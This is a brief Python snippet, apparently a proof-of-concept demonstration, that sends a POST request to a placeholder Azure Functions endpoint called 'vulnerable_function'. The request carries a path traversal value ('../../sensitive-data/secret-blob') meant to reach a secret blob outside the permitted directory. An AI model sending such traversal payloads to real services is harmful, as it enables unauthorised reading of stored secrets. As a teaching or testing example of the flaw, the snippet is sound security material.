import requests
url = "https://example.azurewebsites.net/api/vulnerable_function"
data = {
    "blob_name": "../../sensitive-data/secret-blob"
}
response = requests.post(url, json=data)
print(response.json())
